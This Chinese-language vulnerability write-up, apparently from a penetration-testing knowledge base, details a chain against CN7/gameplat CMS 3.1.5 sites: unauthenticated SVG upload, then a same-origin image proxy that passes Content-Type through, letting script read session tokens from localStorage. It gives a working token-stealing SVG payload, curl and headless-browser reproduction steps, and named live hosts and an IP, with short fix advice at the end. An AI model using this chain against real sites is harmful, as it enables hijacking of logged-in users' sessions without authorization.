# CN7/gameplat 系：零凭据上传 + 主站同源图片代理 /jumpto/img/ 透传 Content-Type → 同源脚本执行 → 读取真实会话键

## 一句话结论

两处既有功能单独都不致命，**组合起来才是链**：

- `POST /api/img/upload`：零凭据，扩展名与 multipart part Content-Type 全由客户端决定，字节级原样落盘
  （上传本体见 kb#186 / kb#872，本条不重复验证上传细节）。
- `GET /jumpto/img/<完整URL>`：无域名白名单、**原样透传上游 Content-Type**、
  无 CSP / 无 `X-Content-Type-Options` / 无 `Content-Disposition`
  （代理本体见 kb#187，但 kb#187 里「仅回传图片内容、文本响应回落 SPA」的判死结论**在部分实例不成立**，
  复用到别的实例时必须重新验一遍 CT 是否透传）。

把上传得到的对象经**主站自己的**代理取回，SVG 里的 `<script>` 就在主站源执行
（`document.domain` = 主站域，不是 CDN 域），可直接读写 `localStorage` 里的会话 token → 全站会话获取。

## 前置条件

- 零账号、零 Cookie、零 Authorization（上传端点与代理端点均无鉴权）。
- 目标为 CN7 CMS / gameplat-cms 3.1.5 系。前端头族 `version: 3.1.5` / `client-type: h5` /
  `tenant: <租户>` / `langue: en`；上传端点缺省也接受。
- 需要一个真浏览器验证脚本执行（`chromium --headless=new --export-dom` 最省事）。

## 复现（六步）

### 1) 造武器 SVG（键名必须多键回退）

```xml
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="60" onload="__go()">
<script><![CDATA[
function A(n,v){document.documentElement.setAttribute(n,String(v))}
function getTok(){
  var g=['ACCESS_TOKEN_WEB','ACCESS_TOKEN_H5','ACCESS_TOKEN'];
  for(var i=0;i<g.length;i++){
    var raw=null; try{raw=localStorage.getItem(g[i])}catch(e){}
    if(raw===null||raw===''||raw==='null')continue;
    var v=raw;
    try{var o=JSON.parse(raw); if(o&&typeof o==='object'&&'value' in o){
      if(o.expires!==-1&&typeof o.expires==='number'&&o.expires<Date.now())continue;
      v=o.value;}}catch(e){}
    var t=String(v).trim(); if(t&&t!=='null')return {key:g[i],token:t};
  }
  return null;
}
function __go(){
  A('data-origin',location.origin);
  A('data-exec','EXEC_'+document.domain);
  var r=getTok();
  A('data-token-key', r?r.key:'NONE');
  A('data-token-value', r?r.token:'NONE');
  // 枚举全部键，用于排除自写自读伪像
  var a=[],n=localStorage.length;
  for(var i=0;i<n;i++){var k=localStorage.key(i);a.push(k+'='+String(localStorage.getItem(k)).slice(0,48));}
  A('data-allkeys', n+'::'+a.join(' || '));
}
]]></script></svg>
```

> **不要只读 `access_token`**：1220030 系 build 里该键根本不存在（读它恒 NULL/NONE），
> 这是历史 finding#53041 得到 NO_TOKEN 假阴性的真正原因。真实键是 `ACCESS_TOKEN_WEB` /
> `ACCESS_TOKEN_H5` / `ACCESS_REFRESH_TOKEN`，值是 `{"value":"<token>","expires":-1}` 的 JSON 外壳。

### 2) 零凭据上传

```bash
curl -s -X POST https://<主站>/api/img/upload \
  -H 'version: 3.1.5' -H 'client-type: h5' -H 'tenant: <租户>' -H 'langue: en' \
  -F 'file=@proof.svg;filename=proof.svg;type=image/svg+xml'
# → 200 {"code":0,"data":"https://img.<CDN域>/202611/<uuid>.svg","succeed":true,"message":"Success"}
```

### 3) 经主站同源代理取回（决定性一步）

```bash
curl -s -D- "https://<主站>/jumpto/img/https://img.<CDN域>/202611/<uuid>.svg"
```

判据：`HTTP 200` + `content-type: image/svg+xml` + 正文与上传内容**逐字节一致**（md5/cmp 对比）；
响应头必须逐条确认 **无** `Content-Security-Policy`、**无** `X-Content-Type-Options`、
**无** `Content-Disposition`。

### 4) 浏览器实证「脚本真的在主站源执行」

```bash
env -u http_proxy -u https_proxy /snap/bin/chromium --headless=new --no-sandbox --disable-gpu \
  --no-proxy-server --virtual-time-budget=9000 --export-dom \
  "https://<主站>/jumpto/img/https://img.<CDN域>/202611/<uuid>.svg"
# → data-origin="https://<主站>"  data-domain="<主站域>"  data-exec="EXEC_<主站域>"
```

`data-exec` 里的域名是**主站域名**（不是 CDN 域）= 同源执行成立。

### 5) 排除「自写自读」伪像（必做，否则结论不成立）

- 同一 profile **二次**加载一个**只读** SVG（脚本里没有任何 `setItem`）→ 上一轮写入的哨兵仍在，
  且 DOM 标 `data-mode="read-only"` ⇒ 存储跨请求持久。
- 换**新 profile**，先打开 `https://<主站>/`（真实应用首页）让应用自己写存储，再加载只读 SVG →
  `data-allkeys` 应列出应用自己的键（实测 15 个，含真实 `ACCESS_UUID=<32位>`、`CLIENT_TYPE=web`、
  `SP_OPTIONS_SETTING`、`CMS_USER_REMEMBER={username:null,password:null}` 等）⇒ 读到的是真实应用存储。

### 6) 应用侧佐证「本地存储值就是会话凭据」

```bash
# 向 localStorage 植入随机哨兵 token，然后打开真实首页并抓 netlog
/snap/bin/chromium ... --log-net-log=netlog2.json --net-log-capture-mode=IncludeSensitive https://<主站>/
grep -c '<哨兵字符串>' netlog2.json      # → 24
```

命中处形如 `Authorization: <token>`（**无 Bearer 前缀**），出现在真实业务请求（如 `/api/sport/match/list`）中
⇒ 应用确实把本地存储值当会话凭据发出，同源脚本读到的 token 格式可直接复用。
**边界**：用植入的伪造值打 `/api/user/info` → 200 / 86B / `{"code":401,...}`，
服务端不认伪造值 ⇒ 本条是「**读取真实有效 token**」的会话获取链，**不是令牌伪造**。

## 判据表

| 观测 | 含义 |
|---|---|
| 上传 200 + `code:0` + 返回 `img.<CDN域>` URL | 零凭据上传成立 |
| `filename=x.png` + `type=text/html` → 回读 CT 为 `text/html`；`filename=x.html` + `type=image/png` → 回读 `image/png` | 服务端按 multipart **part type** 落库，不按扩展名，双向可控 |
| 高熵二进制（含 `\x00\x01\x02`）以 `.html` 上传后回读 md5 与本地一致 | 不重编码 / 不压缩 / 不杀内容 |
| 代理 200 + 原 CT + 正文原样，且无 CSP/nosniff/Content-Disposition | 代理透传成立 |
| `--export-dom` 里出现脚本写的属性且值含主站域名 | **同源执行成立（决定性证据）** |
| 非白名单域返回 502 openresty 而非 403 | 无域名白名单 |
| `/jumpto/foo/...` 返回 SPA 兜底 | 生效前缀精确为 `/jumpto/img/` |
| 只读 SVG 二次加载哨兵仍在 + 新 profile 能枚举出应用自写键 | 排除自写自读，读到真实存储 |
| netlog 里 `Authorization: <植入值>` 命中 | 应用把 localStorage 当会话凭据 |

## 实例差异记录（必须逐实例重验）

1) **localStorage 键名随实例不同，且不要相信 bundle 里的字符串**：
   - `n1nnn.com`：`ACCESS_TOKEN_H5` 系；
   - `781ksj.1220030.com`（122.vip 同后端，2026-11-10 实测）：真实运行时键为
     `ACCESS_TOKEN_WEB` / `ACCESS_TOKEN_H5` / `ACCESS_REFRESH_TOKEN`（JSON`{value,expires}` 外壳，`expires:-1`）；
     `ACCESS_TOKEN`、`ACCESS_AGENT_WEB/H5`、`access_token` 全部 **NULL**。
     bundle 里虽有 `localStorage['access_token']` 字样（26 处），但该 build 运行时不写该键 ——
     **静态 grep 不能替代运行时枚举**（历史 finding#53041 的 NO_TOKEN 即此假阴性）。
   - 武器脚本必须多键回退 + `JSON.parse` 取 `.value` + 判 `expires`。

2) **同源分区**：本实例脚本在 `https://781ksj.1220030.com`（:443）执行成立；
   裸 IP `38.55.209.13:8457` 得 `data-origin="https://38.55.209.13:8457"`，
   `781ksj.1220030.com:8458` 得 `data-origin="https://781ksj.1220030.com:8458"` ——
   **端口不同即不同源**，这两条通道取不到主站 443 的 localStorage。
   多入口只证明「应用层缺陷、非单节点配置」，**投递面仍以主站 443 为唯一有效项**。

3) **该实例不构成内网可达性 oracle**：
   - `/jumpto/img/https://127.0.0.1:9/x.png` → 502 / 556B
   - `/jumpto/img/https://nonexist-<rand>.example/a.png` → 502 / 556B（md5 相同）
   ⇒ 死端口与不存在域逐字节同形、零区分度。
   另：`/jumpto/img/http://...`（http 前缀）被 nginx try_files 短路 → 200 / 104526B SPA 兜底。

## 边界（不要超卖）

- **上传落地路径不可控**：`path/dir/name/fileName/folder/prefix/key/objectKey/ossKey/ext/suffix/
  savePath/uploadPath/bucket/module` 共 14 个 form 字段 + query `?dir=&path=&name=` + filename 内嵌 `../`
  与子目录，全部被忽略；目录段恒为服务端当期 UTC 年月（如 `202611`），文件名恒为 uuid4，
  同文件两次上传得不同 uuid。⇒ **无法预置命中站点已引用的路径**，升级不依赖路径可控，只依赖第 3 步的代理通道。
- 需要诱导**已登录**受害者访问一条 `/jumpto/img/...` URL，**非自动触发**，故定 high 而非 critical。
- token 外带未证实：脚本可发起出站 img/fetch（DOM 报 sent），但本机回连监听零命中（容器/代理/PNA 限制）。
- 内网可达性 oracle 不可靠（见实例差异 3），不要据此扩大为内网扫描。

## 失败时的常见原因

1. **代理返回大体积 `text/html`（SPA 兜底）** → 前缀写错（必须 `/jumpto/img/`，不是 `/jumpto/`），
   或该实例确实加了白名单。
2. **回读 CT 变成 `application/octet-stream` / `text/plain`** → 该实例把 CT 归一了，链条断裂。
   这正是 kb#187 在另一实例上观察到的行为，**不同实例行为不同，必须重验**。
3. **SVG 打开了但脚本不执行** → 响应带了 `X-Content-Type-Options: nosniff` 且 CT 不对；
   或者把 SVG 放在 `<img src=` 里渲染（`<img>` 上下文不执行脚本），必须**直接导航**到该 URL。
4. **上传 401** → 该实例的 `/api/img/upload` 有鉴权（部分实例无）；对照 `/api/file/upload` 常为 401。
5. **上传返回的域名与主站不同源** → 只有走 `/jumpto/img/` 代理才回到主站源；直接打开 CDN 域跨源、不成立。
6. **浏览器里 `data-token-key="NONE"`** → 先换键名（本表 1），再排除会话确实未登录；
   **不要因为读 `access_token` 为空就判站点无此漏洞**。

## 修复建议

1. `/jumpto/img/`：加域名白名单 + 强制 CT 归一为 `image/png|jpeg|gif|webp` +
   `X-Content-Type-Options: nosniff` + `Content-Disposition: attachment`。
2. 上传端点：加鉴权 + 扩展名/魔数双白名单 + 服务端重编码（去 SVG/HTML 能力）。
3. 主站响应加 CSP（至少 `script-src 'self'`），并对 SVG 单独禁 `script`。
4. 会话载体改为 HttpOnly Cookie，避免同源脚本直读 localStorage。